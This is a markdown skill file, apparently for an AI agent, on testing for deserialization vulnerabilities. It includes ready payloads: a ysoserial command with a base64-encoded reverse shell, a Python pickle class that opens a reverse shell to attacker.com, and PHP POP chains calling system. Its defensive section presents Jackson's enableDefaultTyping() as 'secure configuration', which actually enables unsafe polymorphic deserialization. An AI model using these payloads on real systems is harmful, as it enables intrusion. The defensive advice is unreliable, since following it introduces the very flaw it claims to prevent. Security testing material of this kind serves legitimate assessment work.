---
name: deserialization-testing
description: Professional skills and methodology for deserialization vulnerability testing
version: 1.0.0
---

# Deserialization Vulnerability Testing

## Overview

Deserialization vulnerabilities arise when an application deserializes untrusted data, potentially leading to remote code execution, denial of service, and more. This skill provides methods for detecting, exploiting, and defending against deserialization vulnerabilities.

## Vulnerability Principle

When an application deserializes data into objects and the data source is untrusted, attackers can construct malicious serialized data that executes arbitrary code during the deserialization process.

## Common Formats

### Java

**Common Libraries:**
- Java native serialization
- Jackson
- Fastjson
- XStream
- Apache Commons Collections

### PHP

**Common Functions:**
- unserialize()
- json_decode()

### Python

**Common Modules:**
- pickle
- yaml
- json

### .NET

**Common Classes:**
- BinaryFormatter
- SoapFormatter
- DataContractSerializer

## Testing Methods

### 1. Identifying Serialized Data

**Java Serialization Signatures:**
```
AC ED 00 05 (hex)
rO0 (Base64)
```

**PHP Serialization Signatures:**
```
O:8:"stdClass"
a:2:{s:4:"test";s:4:"data";}
```

**Python pickle Signatures:**
```
\x80\x03
```

### 2. Detecting Deserialization Points

**Common Locations:**
- Cookie values
- Session data
- API parameters
- File uploads
- Cache data
- Message queues

### 3. Java Deserialization

**Apache Commons Collections Exploitation:**
```java
// Generate payload using ysoserial
java -jar ysoserial.jar CommonsCollections1 "command" > payload.bin
```

**Common Gadget Chains:**
- CommonsCollections1-7
- Spring1-2
- ROME
- Jdk7u21

### 4. PHP Deserialization

**Basic Testing:**
```php
<?php
class Test {
    public $cmd = "id";
    function __destruct() {
        system($this->cmd);
    }
}
echo serialize(new Test());
// O:4:"Test":1:{s:3:"cmd";s:2:"id";}
?>
```

**Magic Method Exploitation:**
- __destruct()
- __wakeup()
- __toString()
- __call()

### 5. Python pickle

**Basic Testing:**
```python
import pickle
import os

class RCE:
    def __reduce__(self):
        return (os.system, ('id',))

pickle.dumps(RCE())
```

## Exploitation Techniques

### Java RCE

**Using ysoserial:**
```bash
# Generate payload
java -jar ysoserial.jar CommonsCollections1 "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEuMTAwLzQ0NDQgMD4mMQ==}|{base64,-d}|{bash,-i}" > payload.bin

# Base64 encode
base64 -w 0 payload.bin
```

**Manual Construction:**
```java
// Construct malicious objects using gadget chains
// Reference ysoserial source code
```

### PHP RCE

**Using POP Chains:**
```php
<?php
class A {
    public $b;
    function __destruct() {
        $this->b->test();
    }
}

class B {
    public $c;
    function test() {
        call_user_func($this->c, "id");
    }
}

$a = new A();
$a->b = new B();
$a->b->c = "system";
echo serialize($a);
?>
```

### Python RCE

**Pickle RCE:**
```python
import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        return (os.system, ('bash -i >& /dev/tcp/attacker.com/4444 0>&1',))

payload = pickle.dumps(RCE())
print(base64.b64encode(payload))
```

## Bypass Techniques

### Encoding Bypass

**Base64 Encoding:**
```
Original: rO0ABXNy...
Encoded: ck8wQUJYTnk...
```

**URL Encoding:**
```
%72%4F%00%AB...
```

### Filter Bypass

**Using Different Gadget Chains:**
- If CommonsCollections is filtered, try Spring
- If a specific version is filtered, try other versions

### Class Name Obfuscation

**Using Reflection:**
```java
Class.forName("java.lang.Runtime").getMethod("exec", String.class)
```

## Tool Usage

### ysoserial

```bash
# List available gadgets
java -jar ysoserial.jar

# Generate payload
java -jar ysoserial.jar CommonsCollections1 "command" > payload.bin

# Generate Base64
java -jar ysoserial.jar CommonsCollections1 "command" | base64
```

### PHPGGC

```bash
# List available gadgets
./phpggc -l

# Generate payload
./phpggc Monolog/RCE1 system id

# Generate encoded payload
./phpggc -b Monolog/RCE1 system id
```

### Burp Suite

1. Intercept requests containing serialized data
2. Use plugins to generate payloads
3. Replace original data
4. Observe responses

## Verification and Reporting

### Verification Steps

1. Confirm ability to control serialized data
2. Verify deserialization triggers code execution
3. Assess impact (RCE, data leakage, etc.)
4. Document complete POC

### Report Key Points

- Vulnerability location and serialized data format
- Gadget chain or exploitation method used
- Complete exploitation steps and PoC
- Remediation recommendations (input validation, use safe serialization, etc.)

## Defensive Measures

### Recommended Solutions

1. **Avoid Deserializing Untrusted Data**
   - Use JSON instead
   - Use safe serialization formats

2. **Input Validation**
   ```java
   // Whitelist class name validation
   private static final Set<String> ALLOWED_CLASSES =
       Set.of("com.example.SafeClass");

   private Object readObject(ObjectInputStream ois) {
       // Validate class name
       // ...
   }
   ```

3. **Use Secure Configuration**
   ```java
   // Jackson configuration
   objectMapper.enableDefaultTyping();
   objectMapper.setVisibility(PropertyAccessor.FIELD,
       JsonAutoDetect.Visibility.ANY);
   ```

4. **ClassLoader Isolation**
   - Use custom ClassLoader
   - Restrict loadable classes

5. **Monitoring and Logging**
   - Log deserialization operations
   - Monitor abnormal behavior

## Notes

- Only perform testing in authorized environments
- Be aware of gadget chain differences across library versions
- Mind payload size limitations during testing
- Understand the target application's dependency library versions
